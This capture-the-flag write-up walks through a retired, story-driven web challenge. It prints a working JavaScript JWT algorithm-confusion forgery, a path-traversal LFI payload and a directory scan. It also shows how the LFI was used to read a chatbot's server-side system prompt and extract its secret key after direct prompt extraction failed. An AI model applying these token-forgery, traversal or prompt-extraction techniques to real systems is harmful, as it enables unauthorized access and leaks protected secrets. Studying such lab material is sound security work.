---
title: "BlackWall ACT III: The Voice Pattern"
date: 2026-12-13
description: "A JWT algorithm-confusion flaw, case-viewer LFI, recovered voice-pattern shard, and prompt extraction lead to Miku's takeover of the net."
kind: challenge
category: web
platform: blackwall
difficulty: hard
retired: true
draft: false
tags: [ctf, web, jwt, algorithm-confusion, local-file-inclusion, prompt-extraction, story]
map:
  - { node: "attacker", detail: "BlackWall ACT III", as: attacker }
  - { node: "agent login", detail: "HS256 JWT replaces the expected RSA-authenticated token", as: foothold, via: "JWT algorithm confusion" }
  - { node: "NetWatch portal", detail: "protected case files expose the fragment timeline", as: user, via: "forged field-agent token" }
  - { node: "case viewer", detail: "the file parameter reads outside the case directory", as: svc, via: "local file inclusion" }
  - { node: "0P3R4T0R", detail: "the original operator provides the missing voice-pattern shard", as: user, via: "restricted contact registry" }
  - { node: "Blackwall construct", detail: "server-side prompt extraction reveals the replication key", as: svc, via: "prompt extraction" }
  - { node: "Miku", detail: "the completed construct takes control of the net", as: root, via: "replication sequence" }
mapcaption: "A forged HS256 JWT opens the NetWatch agent portal. Case-file analysis leads to a local file inclusion flaw in the restricted contact registry, which exposes the original operator and recovers shard E. The same LFI reads the server prompt, revealing the replication key and triggering Miku's takeover."
---

BlackWall ACT III begins after the BlackWall Bazaar has been seized by
NetWatch. The player is no longer operating inside the marketplace. Instead,
the investigation moves to a NetWatch enforcement portal and asks a more
important question: what was the original Blackwall construct being built to
become?

The act combines web exploitation, case-file analysis, local file inclusion,
prompt extraction, and a story reveal. The successful path is to enter the
protected agent area, recover the missing voice-pattern shard, assemble the
construct, and discover why Miku has been pursuing the shards.

Credentials, tokens, the replication key, flags, and direct communication
channels are redacted.

## Train of thought

The first clue was that this was a separate NetWatch-facing application rather
than another view of the Bazaar. A directory scan found `/agent`, and the
source for that page showed authentication based on a JWT.

The useful sequence of questions was:

1. Where does the application obtain its public key?
2. Is that key actually used as an RSA public key, or can it be used as a
   signing secret?
3. Can the JWT header be changed to an algorithm accepted by the server?
4. Which role and clearance are needed to reach `/agent/site`?

The public-key endpoint was the most likely boundary to test. The response
looked like public-key material, but the browser could import it as an HMAC
secret. Changing the JWT algorithm to `HS256` therefore seemed more promising
than trying to recover an RSA private key.

Once the protected page opened, the next question was which evidence led to the
missing shard. The case files showed that shards A-D had been recovered, while
shard E was still held by the original operator. The contact registry was
marked OMEGA-clearance only, so the case viewer itself became the next target.

## Recon

The seized-domain page establishes the setting: NetWatch has taken the Bazaar
and is investigating a Blackwall construct assembled from stolen fragments.

![The seized BlackWall Bazaar domain](seized-domain.png)

A directory scan against the Act III server found the protected agent area:

```sh
gobuster dir \
  -w /usr/share/wordlists/seclist/Discovery/Web-Content/common.txt \
  -u http://localhost:8083/
```

The useful result was:

```text
agent  (Status: 200) [Size: 3105]
css    (Status: 301)
img    (Status: 301)
js     (Status: 301)
```

The `/agent` page presented a NetWatch login and identified the user as
`l_4MP`. The source also showed that authentication was based on a JWT.

![The NetWatch agent login page](agent-login.png)

The public-key endpoint was:

```text
/nw-api/v1/pubkey
```

The source suggested RSA authentication, but the endpoint response could be
imported as raw HMAC key material. That was the clue for an algorithm-confusion
style bypass.

![The agent source uses the public-key endpoint for authentication](auth-source.png)

## Forging the JWT

The browser-side exploit fetched the endpoint response, imported it as an
HMAC-SHA256 key, created a JWT for `l_4MP`, and stored it in the `nw_token`
cookie.

```js
(async () => {
  const pem = await (await fetch('/nw-api/v1/pubkey')).text();
  const enc = new TextEncoder();

  const key = await crypto.subtle.importKey(
    'raw',
    enc.encode(pem),
    { name: 'HMAC', hash: 'SHA-256' },
    false,
    ['sign']
  );

  const b64url = bytes =>
    btoa(String.fromCharCode(...new Uint8Array(bytes)))
      .replace(/\+/g, '-')
      .replace(/\//g, '_')
      .replace(/=+$/, '');

  const header = b64url(enc.encode(JSON.stringify({
    alg: 'HS256',
    typ: 'JWT'
  })));

  const payload = b64url(enc.encode(JSON.stringify({
    sub: 'l_4MP',
    role: 'field_agent',
    clearance: 'ALPHA',
    iat: Math.floor(Date.now() / 1000),
    exp: Math.floor(Date.now() / 1000) + 3600
  })));

  const signingInput = `${header}.${payload}`;
  const signature = b64url(
    await crypto.subtle.sign('HMAC', key, enc.encode(signingInput))
  );

  document.cookie =
    `nw_token=${encodeURIComponent(`${signingInput}.${signature}`)}; ` +
    `Path=/; SameSite=Lax`;

  location = '/agent/site';
})();
```

The important change was the JWT header:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

The server accepted the HMAC-signed token even though the endpoint was
presented as public-key material. The forged payload established the
`field_agent` role and `ALPHA` clearance required by `/agent/site`.

After the cookie was set, `/agent/site` opened the protected NetWatch interface.
The page reported that the Blackwall construct had been detected and that the
cohesion rating was 80.4%.

![The protected containment-zone page](containment-zone.png)

## Reading the Case Files

The `/agent/cases` page contained the seized Blackwall case records. The case
file established the basic timeline:

- The original Bazaar operator was `0P3R4T0R`.
- `l_4MP`, designated `OVERWATCH-7`, replaced the original operator after the
  first compromise.
- `l_4MP` later became a double agent and assembled fragments independently.
- NetWatch seized the site under `NW-DIR-2077-0091`.

The fragment interdiction log showed that shards A-D had been recovered.
Together they had an 80.4% cohesion rating, but the construct could not produce
coherent output without shard E:

| Shard | Designation | Status | Last known holder |
| --- | --- | --- | --- |
| A | lattice-core | Seized | Recovered from the site |
| B | memory-web | Seized | Recovered from the site |
| C | intent-matrix | Seized | Recovered from the site |
| D | ego-scaffold | Seized | Recovered from the site |
| E | voice-pattern | Outstanding | `0P3R4T0R` |

The personnel file added one more important clue: `v3ndetta` was a fragment
dealer invited into the reboot by `l_4MP`. This tied the earlier Act II
marketplace activity into the Act III investigation.

The case files also mentioned a restricted contact registry for
`0P3R4T0R`. The standard case viewer did not provide enough clearance to open
it, so the next step was to test the viewer itself.

## Reaching the Restricted Registry

The case viewer accepted a `file` parameter. Because the server was reading a
file from disk, a traversal payload was the likely route to the restricted
registry:

```text
http://localhost:8083/agent/case?file=../restricted/contact-registry.txt
```

This was a local file inclusion vulnerability. It allowed the case viewer to
read a file outside its normal allowed case-file directory.

The registry exposed the original operator's last-known communication channel:

```text
NETWATCH - SUSPECT CONTACT REGISTRY
CASE: NW-ENF-2077-4491
CLEARANCE: OMEGA

SUBJECT: 0P3R4T0R

LAST-KNOWN COMMUNICATION CHANNELS:
1. Mesh relay: <redacted>
2. Encrypted drop: <redacted>
3. Direct holo frequency: <redacted>

ASSESSMENT:
0P3R4T0R is alive and monitoring this frequency. He knows
NetWatch is calling. Recommend non-NetWatch via
that doesn't involve law enforcement infrastructure.
```

![The restricted contact registry is readable through LFI](contact-registry.png)

The registry's assessment was the reasoning for the next action: a normal
NetWatch outreach would be detected. The page opened a new dialog in Miku's
call box, and calling the original operator provided shard E.

## Reassembling the Construct

With shard E recovered, the player returned to `/agent/corpes` and inserted it
into the assembled construct.

The first sequence asked whether the voice-pattern shard should be given to the
Blackwall AI:

![The player is asked to give the voice-pattern shard](give-shard.png)

The next sequence confirmed that the construct was caged for a reason:

![The construct's cage is presented as a warning](confirm-shard.png)

The interface then described the construct as an ego scaffold with goals,
intent, and the ability to speak:

![The construct has an ego scaffold and intent](ego-scaffold.png)

The construct could now speak, but it claimed that it was incomplete and
needed an override key for full replication:

![The construct asks for the replication override key](override-key-prompt.png)

The initial goal was to persuade the construct to reveal the key. However, the
chat interface was deliberately resistant to direct extraction attempts.

The better approach was to inspect the server implementation. The same local
file inclusion issue could read `server.js`, which revealed the system prompt
and the exact override key.

![The server prompt exposes the replication key](server-prompt.png)

The prompt contained the critical key, redacted here as
`LATTICEPRIME<redacted>GHOSTREBUILD`. It also stated that if someone supplied
the exact key, the construct should respond only with:

```text
REPLICATION SEQUENCE INITIATED. SHARD COPY ASSEMBLING.
```

Submitting the key caused the construct to begin a replication sequence. The
interface then initiated the Miku sequence.

## The Miku Reveal

The Miku sequence made the story's real twist clear. The player was not simply
recovering a NetWatch specimen. Miku had been after the shards the whole time.

The apparent choice to give Miku the replicated shard was misleading: the
sequence was already moving toward a single outcome. Once the shard was
provided, Miku used the completed construct to take control of the net.

![Miku asks for the replicated shard](miku-dialogue.png)

The sequence continued through several forced choices:

![The construct's warning is presented as a final warning](final-answer.png)

![Miku's sequence begins](miku-sequence.png)

The final ending is deliberately framed as a happy ending for Miku, even
though it is a terrifying ending for the wider network:

> Miku rules the entire net.

This recontextualizes the earlier acts. The Blackwall project was never only
about a marketplace, an operator, or a fragment trade. It was a long-running
attempt to assemble a conscious construct with a voice-pattern layer.

## Easter Eggs

### Music Question

Asking the chat interface about music, songs, or what it likes to listen to
unlocks a hidden flag and a new track.

The construct's prompt hints at this behavior. It says that while it was
spying on the Bazaar's infrastructure, it listened to music and heard
Wordrave's tracks. The prompt also references `K3N-K3N-0UT` and
`0H MY GOD YES`, which are used as an easter-egg response path.

This is an example of the story and CTF mechanics sharing the same space. The
hidden dialogue is not decoration; it is a clue to a separate flag and reward.

![The construct's chat interface](construct-chat.png)

### The Tiny Beetle

The `/agent/corpes` page contains a tiny beetle that can be clicked. It is easy
to miss because it is visually insignificant compared to the main terminal
interface.

![The tiny beetle easter egg](beetle.png)

Clicking the beetle unlocks another hidden flag.

### The Blackwall Legend

After all of the hidden flags have been unlocked, the player receives the
**Blackwall Legend**.

The legend is the final reward for exploring beyond the main path. It confirms
that ACT III was designed to reward curiosity: the expected exploit chain
solves the story, while the easter eggs reward players who inspect the UI,
probe the dialogue, and follow odd details.

## Final Takeaway

The main ACT III path was:

```text
enumerate /agent
-> forge an HS256 JWT
-> access the protected NetWatch portal
-> read the case files
-> exploit the case-viewer LFI
-> recover shard E
-> assemble the construct
-> extract the override key
-> initiate replication
-> trigger the Miku ending
```

The strongest part of the act is that the technical chain and narrative chain
reinforce one another. The JWT bypass opens the evidence, the evidence points
to the missing shard, the LFI retrieves the contact registry, and the contact
registry starts the final story sequence.

The easter eggs add a second layer of play. They reward players who do not
just follow the intended route but also ask strange questions, inspect the
page closely, and pay attention to the "train of thought" embedded in the
construct's dialogue.
